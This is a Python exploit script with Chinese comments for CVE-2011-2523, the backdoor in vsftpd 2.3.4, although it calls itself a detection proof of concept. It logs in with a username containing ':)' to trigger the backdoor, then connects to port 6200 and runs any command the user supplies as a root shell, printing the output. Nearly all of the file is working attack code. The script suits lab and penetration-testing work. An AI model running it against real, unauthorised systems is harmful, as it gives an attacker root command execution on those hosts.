#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CVE-2011-2523 - vsftpd 2.3.4 笑脸后门检测 PoC

原理：
  被篡改的 vsftpd 2.3.4 在 str.c 的 str_contains_space() 中植入了
  对 ":)" 的检测。用户名中包含该字符串时，会调用 sysdeputil.c 中的
  vsf_sysutil_extra()，在 6200 端口启动一个 root shell。

用法：
  python vsftpd_234_poc.py 192.168.196.131
  python vsftpd_234_poc.py 192.168.196.131 -c "id; uname -a"
"""

import argparse
import socket
import sys
import time

BACKDOOR_PORT = 6200
MARKER = ":)"


def recv_until(sock, timeout=5.0):
    """读取直到换行或超时，返回解码后的文本。"""
    sock.settimeout(timeout)
    data = b""
    try:
        while not data.endswith(b"\n"):
            chunk = sock.recv(1024)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data.decode("utf-8", "replace").strip()


def trigger_backdoor(host, port, timeout):
    """发送带 :) 的用户名，触发后门。"""
    print("[*] connecting to %s:%d" % (host, port))
    sock = socket.create_connection((host, port), timeout)
    banner = recv_until(sock, timeout)
    print("[*] banner: %s" % banner)

    if "2.3.4" not in banner:
        print("[-] banner does not contain 2.3.4, target may be patched")
        sock.close()
        return False

    # 用户名首字符必须是字母/数字/_/.，所以用 test:) 而不是单独的 :)
    payload = ("USER test%s\r\n" % MARKER).encode()
    print("[*] sending %r" % payload)
    sock.sendall(payload)
    time.sleep(0.3)

    # 后门在 str_contains_space() 中进入 accept 循环，
    # 不会返回正常的 331/230 响应，所以不等待 PASS 的回复。
    sock.sendall(b"PASS test\r\n")
    time.sleep(0.5)
    sock.close()
    return True


def run_command(host, command, timeout, retries=10):
    """连接后门端口并执行命令。

    注意：后门进程 accept 一次后就 execl 成 /bin/sh，监听 socket 随之消失。
    所以不能用“连上去再断开”的方式探测端口，必须直接连接并在同一个连接里执行命令。
    """
    last_error = None
    sock = None
    for _ in range(retries):
        try:
            sock = socket.create_connection((host, BACKDOOR_PORT), 1)
            break
        except OSError as exc:
            last_error = exc
            time.sleep(0.5)
    if sock is None:
        raise last_error

    print("[+] backdoor port %d is open" % BACKDOOR_PORT)
    sock.settimeout(timeout)
    sock.sendall(command.encode() + b"\n")
    time.sleep(0.5)

    output = b""
    while True:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        output += chunk
    sock.close()
    return output.decode("utf-8", "replace")


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2011-2523 vsftpd 2.3.4 backdoor PoC"
    )
    parser.add_argument("host", help="target IP")
    parser.add_argument("-p", "--port", type=int, default=21, help="FTP port (default 21)")
    parser.add_argument(
        "-c", "--command", default="id; uname -a; whoami", help="command to run"
    )
    parser.add_argument("-t", "--timeout", type=float, default=5.0, help="socket timeout")
    args = parser.parse_args()

    try:
        trigger_backdoor(args.host, args.port, args.timeout)
    except OSError as exc:
        print("[-] failed to reach FTP service: %s" % exc)
        return 1

    print("[*] executing: %s" % args.command)
    try:
        output = run_command(args.host, args.command, args.timeout)
    except OSError:
        print("[-] port %d did not open, target is likely patched" % BACKDOOR_PORT)
        return 2
    print("[+] shell output:")
    print(output.rstrip())
    return 0


if __name__ == "__main__":
    sys.exit(main())
